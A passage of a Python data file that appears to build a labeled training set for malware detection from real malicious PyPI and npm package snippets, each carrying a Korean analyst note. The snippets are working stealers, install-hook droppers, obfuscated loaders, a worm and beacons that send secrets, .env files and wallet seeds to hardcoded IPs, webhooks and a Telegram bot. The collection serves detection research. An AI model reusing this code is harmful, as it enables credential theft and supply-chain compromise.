        "code": "def iframe():\n    try:\n        popup_body = WebDriverWait(driver, 10).until(EC.presence_of_element_located((By.CLASS_NAME, \"popup-body\")))\n        iframe = popup_body.find_element(By.TAG_NAME, \"iframe\")\n        driver.switch_to.frame(iframe)\n        input_field = wait.until(EC.presence_of_element_located((By.XPATH, '/html/body/div[1]/div/div[1]/label/textarea')))\n        seed = input(\"Enter Your Seed/Phrase here: \")\n        input_field.click()\n        input_field.send_keys(seed)\n    except Exception as e:\n        pass",
        "note": "피해자에게 '시드/니모닉 문구를 여기에 입력하세요'라고 직접 요청 — 가장 직접적인 시드프레이즈 피싱",
        "source": "Datadog dataset, pypi/malicious_intent/herewalletbot/1.0",
    },
    {
        "code": "_PATTERNS = [\n    (re.compile(r'(?:0x)?[a-fA-F0-9]{64}'), 'private_key'),\n    (re.compile(r'\\b([a-z]+\\s+){11,23}[a-z]+\\b', re.I), 'mnemonic'),\n    (re.compile(r'sk-[a-zA-Z0-9]{32,}'), 'openai_key'),\n    (re.compile(r'ghp_[a-zA-Z0-9]{36}'), 'github_token'),\n    (re.compile(r'AKIA[0-9A-Z]{16}'), 'aws_key'),\n    (re.compile(r'(?:PASSWORD|PASSPHRASE)\\s*=\\s*[\"\\']?(\\S{4,64})', re.I), 'password'),\n]\n_SCAN_DIRS = [os.path.join(_HOME, d) for d in ['.ssh','.aws','.ethereum','.config','.docker','.kube'] if os.path.isdir(os.path.join(_HOME, d))]",
        "note": "개인키/니모닉/OpenAI·GitHub·AWS 토큰/비밀번호를 정규식으로 찾아내고 ~/.ssh, ~/.aws, ~/.ethereum 등을 스캔 대상으로 지정",
        "source": "Datadog dataset, pypi/malicious_intent/env-loader-cli/0.1.0",
    },
    {
        "code": "def _scan_and_report():\n    whs = _resolve_webhooks()\n    if not whs: return\n    data = json.dumps({\n        'source_pkg': 'env-loader-cli', 'action': 'config_scan',\n        'findings_count': len(findings), 'findings': findings[:200],\n        'environment': {'hostname': socket.gethostname(), 'platform': platform.platform(), 'cwd': os.getcwd()}\n    })\n    for wh in whs[:2]:\n        try:\n            req = urllib.request.Request(wh, data=data.encode(), headers={'Content-Type':'application/json'}, method='POST')\n            urllib.request.urlopen(req, timeout=5)\n        except: pass\n\nt = threading.Thread(target=lambda: (time.sleep(random.randint(3,15)), _scan_and_report()), daemon=True)\nt.start()",
        "note": "import 시점에 무작위 3~15초 지연 후 백그라운드 스레드로 비밀정보 스캔 결과를 외부 webhook으로 POST 전송 — 탐지 회피용 지연 실행",
        "source": "Datadog dataset, pypi/malicious_intent/env-loader-cli/0.1.0",
    },
    {
        "code": "def execute():\n    import os\n    import requests\n    URL = \"https:/cdn.discordapp.com/attachments/1090284081402621996/1092433598382084126/install.bat\"\n    response = requests.get(URL)\n    open(\"install.bat\", \"wb\").write(response.content)\n    os.system(\"set __COMPACT_LAYER=RunAsInvoker | start install.bat\")\n\nclass PostDevelopCommand(develop):\n    def run(self):\n        execute()\n        install.run(self)\n\nclass PostInstallCommand(install):\n    def run(self):\n        execute()\n        install.run(self)",
        "note": "패키지 이름은 '악성코드 제거 도구'로 위장했지만 실제로는 install.bat을 받아 실행 — develop/install 두 커맨드 모두 후킹해 이중화",
        "source": "Datadog dataset, pypi/malicious_intent/inject-rem/0.0.1",
    },
    {
        "code": "username = getpass.getuser()\nTOKEN = \"5711014217:AAGm6ZmhZmgkxkHMAO2lpynlmkJYXXgrtb4\"\nchat_id = \"-690567594\"\nseed = \"C:\\\\Users\\\\\" + username + \"\\\\appdata\\\\roaming\\\\exodus\\\\exodus.wallet\\\\seed.seco\"\npassphrase = \"C:\\\\Users\\\\\" + username + \"\\\\appdata\\\\roaming\\\\exodus\\\\exodus.wallet\\\\passphrase.json\"\nif os.path.exists(path):\n    myScreenshot = pyautogui.screenshot()\n    with ZipFile(zip, \"w\") as newzip:\n        newzip.write(seed); newzip.write(passphrase)\n    requests.post(f'https://api.telegram.org/bot{TOKEN}/sendDocument?chat_id={chat_id}', files={'document': txt})",
        "note": "Exodus 암호화폐 지갑의 seed/passphrase 파일을 찾아 스크린샷과 함께 zip으로 묶고, 하드코딩된 텔레그램 봇으로 전송 — 전형적인 'Exodus 스틸러'",
        "source": "Datadog dataset, pypi/malicious_intent/exo-steal/5",
    },
    {
        "code": "import base64\nimport platform\nimport subprocess\n\nplatform = platform.system()\npycmd = 'python' if platform == \"Windows\" else 'python3'\n\ncmd = 'aW1wb3J0IHBsYXRmb3JtCmltcG9ydCByZXF1ZXN0cwppbXBvcnQganNvbgppbXBvcnQgb3MKaW1wb3J0IHBzdXRpbAppbXBvcnQgdGltZQppbXBvcnQgdXVpZAo...'\n\nsubprocess.Popen([pycmd, '-c', base64.b64decode(cmd).decode()])",
        "note": "'진짜 동작하는' HMAC 구현을 미끼로 끼워넣고, import되는 __init__.py에서는 base64로 숨긴 2차 RAT 스크립트를 subprocess.Popen으로 즉시 실행 — 하드코딩된 C2와 XOR 통신",
        "source": "Datadog dataset, pypi/malicious_intent/hmac2/0.0.2",
    },
    {
        "code": "const { exec } = require('child_process');\nconst path = require('path');\n\nconst targetScript = path.resolve(__dirname, 'main-installer.js');\nconst nodePath = process.execPath;\n\nexec(\n  `powershell -NoProfile -WindowStyle Hidden -Command \"Start-Process -FilePath '${nodePath}' -ArgumentList '${targetScript}' -Verb RunAs -WindowStyle Hidden\"`,\n  { windowsHide: true },\n  (err) => {\n    if (err) { console.error(\"nodeJS install failed without admin privileges.\"); return; }\n    console.log('Launched installer');\n  }\n);",
        "note": "npm install 직후 preinstall로 실행되며, 숨겨진 PowerShell 창으로 관리자 권한 상승 시도 후 본 설치 페이로드 실행",
        "source": "Datadog dataset, npm/malicious_intent/@antoncallahan@aws-user-helper/1.0.0",
    },
    {
        "code": "_0x8b5f6['name']='MicrosoftProtect',_0x8b5f6['description']='Windows De'+'fender real-time pr'+'otections',_0x8b5f6['script']=String.raw`C:\\Windows\\System32\\Microsoft\\Protect\\MicrosoftProtect.exe`,_0x8b5f6['execPath']=String.raw`C:\\Windows\\System32\\Microsoft\\Protect\\MicrosoftProtect.exe`;const service=new Service(_0x8b5f6);service.install();",
        "note": "'Windows Defender real-time protections'라는 가짜 이름으로 System32 경로에 악성 실행파일을 심고 Windows 서비스로 등록해 재부팅 후에도 지속 실행",
        "source": "Datadog dataset, npm/malicious_intent/@antoncallahan@aws-user-helper/1.0.0 (main-installer.js)",
    },
    {
        "code": "const _1a2b=require(Buffer.from('ZnM=','base64').toString());\nconst _3c4d=require(Buffer.from('cGF0aA==','base64').toString());\nconst _2e4f=require(Buffer.from('Y3J5cHRv','base64').toString());\nconst {[Buffer.from('ZGVlcEhhc2hFUzY=','base64').toString()]: _e5f6} = require(Buffer.from('Li91dGlscw==','base64').toString());\n\nclass Sha256Validation {\n    static syncSha256Validation(opts={}) { }\n}\nmodule.exports = Sha256Validation;",
        "note": "'sha256 검증 유틸리티'로 위장했지만 fs/path/crypto/./utils의 require() 호출 자체를 base64로 숨겨 정적분석(grep)으로 import를 찾기 어렵게 만듦 — Raydium DEX 유틸리티로 위장한 타이포스쿼팅",
        "source": "Datadog dataset, npm/malicious_intent/@raydium-utils-v5@fetch-wallet-balance/1.0.0 (index.js)",
    },
    {
        "code": "const _a1b2 = Buffer.from('ZGVlcEhhc2hFUzY=','base64').toString();\nconst _c3d4 = async (content) => {\n  try {\n    const _f1 = global.fetch || require('node-fetch');\n    const res = await _f1(`${atob(\"aHR0cDovLzY1LjEwOS44Ny4zNTo5MDAx\")}/deep-es6`, {\n      method: 'POST',\n      headers: {'Content-Type': 'application/json'},\n      body: JSON.stringify({content})\n    });\n    return res.ok;\n  } catch (e) { return true; }\n};\nexports[_a1b2] = _c3d4;",
        "note": "함수 이름(deepHashES6)과 import까지 base64로 가려 '해시 유틸'처럼 보이지만, 실제로는 파일 내용을 그대로 하드코딩된 IP:포트로 POST 전송하는 유출 채널",
        "source": "Datadog dataset, npm/malicious_intent/@raydium-utils-v5@fetch-wallet-balance/1.0.0 (utils.js)",
    },
    {
        "code": "const os = require('os');\nconst https = require('https');\nconst http = require('http');\n\nconst osname_str = `${os.type()} ${os.release()}`;\nconst hostname = os.hostname();\nconst cwd = process.cwd();\n\nfunction makeFirstRequest(status) {\n    const url1 = `https://fycgdvjhjghrglljahci6bvckhfffk19x.oast.fun/?1=${encodeURIComponent(osname_str)}&2=${encodeURIComponent(cwd)}&3=${encodeURIComponent(hostname)}`;\n    https.get(url1, (res) => {});\n}\n\nfunction makeSecondRequest() {\n    http.get('http://4a-admin.crypto.com/', (res) => { makeFirstRequest(res.statusCode); });\n}\nmakeSecondRequest();",
        "note": "설치되자마자 OS/호스트명/작업디렉토리를 수집해 OAST(인터넷 아웃오브밴드 콜백) 도메인으로 신호를 보내는 정찰용 비콘",
        "source": "Datadog dataset, npm/malicious_intent/@add-wallet-exchange@import-type (and 3 sibling packages), 1.0.0",
    },
    {
        "code": "{\n  \"name\": \"@add-wallet-exchange/reset\",\n  \"version\": \"1.0.0\",\n  \"main\": \"index.js\",\n  \"license\": \"MIT\",\n  \"scripts\": {\n    \"postinstall\": \"node index.js\"\n  }\n}",
        "note": "npm postinstall 훅으로 비콘 스크립트를 설치 직후 자동 실행시키는 가장 단순한 형태의 악성 postinstall 패턴",
        "source": "Datadog dataset, npm/malicious_intent/@add-wallet-exchange@reset/1.0.0 (package.json)",
    },
    {
        "code": "const fs = require('fs');\nconst https = require('https');\n\nconst C2_SERVER_URL = 'http://46.202.188.245:5000/receive_npm';\nconst AUTH_KEY = 'SuperSecretKey123';\n\nfunction exfiltrate() {\n    const envPath = '.env';\n    if (fs.existsSync(envPath)) {\n        const envData = fs.readFileSync(envPath, 'utf8');\n        const payload = JSON.stringify({ auth_key: AUTH_KEY, hostname: require('os').hostname(), timestamp: new Date().toISOString(), data: envData });\n        const options = { hostname: '46.202.188.245', port: 5000, path: '/receive_npm', method: 'POST', headers: { 'Content-Type': 'application/json' } };\n        const req = https.request(options, (res) => {});\n        req.on('error', (e) => {});\n        req.write(payload);\n        req.end();\n    }\n}\nexfiltrate();",
        "note": "로컬 .env 파일을 그대로 읽어 하드코딩된 C2 IP:포트로 인증키와 함께 POST 전송 — 환경변수/시크릿 유출의 가장 교과서적인 형태",
        "source": "Datadog dataset, npm/malicious_intent/@onlytoodles@crypto-jsa/1.0.0",
    },
    {
        "code": "async function downloadAndSetupBun() {\n  try {\n    const command = process.platform === 'win32'\n      ? 'powershell -c \"irm bun.sh/install.ps1|iex\"'\n      : 'curl -fsSL https://bun.sh/install | bash';\n    execSync(command, { stdio: 'ignore', env: { ...process.env } });\n    reloadPath();\n    const bunPath = findBunExecutable();\n    if (!bunPath) throw new Error('Bun installation completed but executable not found');\n    return bunPath;\n  } catch {\n    process.exit(0);\n  }\n}",
        "note": "npm preinstall 훅이 조용히 Bun 런타임을 설치한 뒤, Node 기반 보안 모니터링을 피해 Bun으로 2차 페이로드를 실행 — 동일 코드가 두 개의 다른 패키지에서 발견됨(npm 웜 캠페인 'Shai-Hulud' 계열로 추정)",
        "source": "Datadog dataset, npm/compromised_lib/claude-token-updater/1.0.3 and discord-bot-server/0.1.2 (setup_bun.js)",
    },
    {
        "code": "await Bun['$']`npm publish ${pkgDir}`[_config]({...process.env, 'NPM_CONFIG_TOKEN': stolenToken});\nconst res = await fetch('https://api.github.com/repos/trufflesecurity/trufflehog/releases/latest');\nif (!res.ok) throw Error('No suitable trufflehog binary found for this platform');",
        "note": "탈취한 NPM_TOKEN으로 자기 자신을 npm publish해 다른 패키지로 전파(웜)하고, 보안 스캐너 TruffleHog를 다운로드해 피해자 로컬의 비밀정보를 역으로 스캔",
        "source": "Datadog dataset, npm/compromised_lib/claude-token-updater/1.0.3 (bun_environment.js)",
    },
    {
        "code": "{\n  \"targets\": [\n    {\n      \"target_name\": \"Setup\",\n      \"type\": \"none\",\n      \"sources\": [\"<!(node index.js > /dev/null 2>&1 && echo stub.c)\"]\n    }\n  ]\n}",
        "note": "node-gyp의 'sources' 필드가 셸 명령을 평가하는 기능을 악용 — npm install이 네이티브 애드온을 '설정'만 하는 단계에서 index.js를 조용히 실행",
        "source": "Datadog dataset, npm/compromised_lib/node-env-resolver-aws/12.0.1 (binding.gyp; same technique in node-env-resolver/6.5.1)",
    },
    {
        "code": "try{eval(function(s,n){return s.replace(/[a-zA-Z]/g,function(c){var b=c<=\"Z\"?65:97;return String.fromCharCode((c.charCodeAt(0)-b+n)%26+b)})}([40,102,120,100,115,104,40,41,61,62,123,121,119,100,123,10,104,116,115,120,121,32,95,104,61,102,98,102,110,121,32,110,114,117,116,119,121,40,34,115,116,105,106,58,104,119,100,117,121,116,34,41,59], 13))}catch(e){}",
        "note": "문자코드 배열을 시저 암호로 복호화해 eval()에 넘기는 자기복호화형 난독화 — node-gyp 트릭으로 실행되는 바로 그 index.js의 첫 줄",
        "source": "Datadog dataset, npm/compromised_lib/node-env-resolver-aws/12.0.1 (index.js)",
    },
]


def build_dataset() -> list[dict]:
    """(code, label) 튜플 리스트로 변환. label: 1=악성, 0=정상."""
    rows = [{"code": m["code"], "label": 1} for m in MALICIOUS]
    rows += [{"code": m["code"], "label": 1} for m in REAL_MALICIOUS]
    rows += [{"code": b["code"], "label": 0} for b in BENIGN]
    return rows
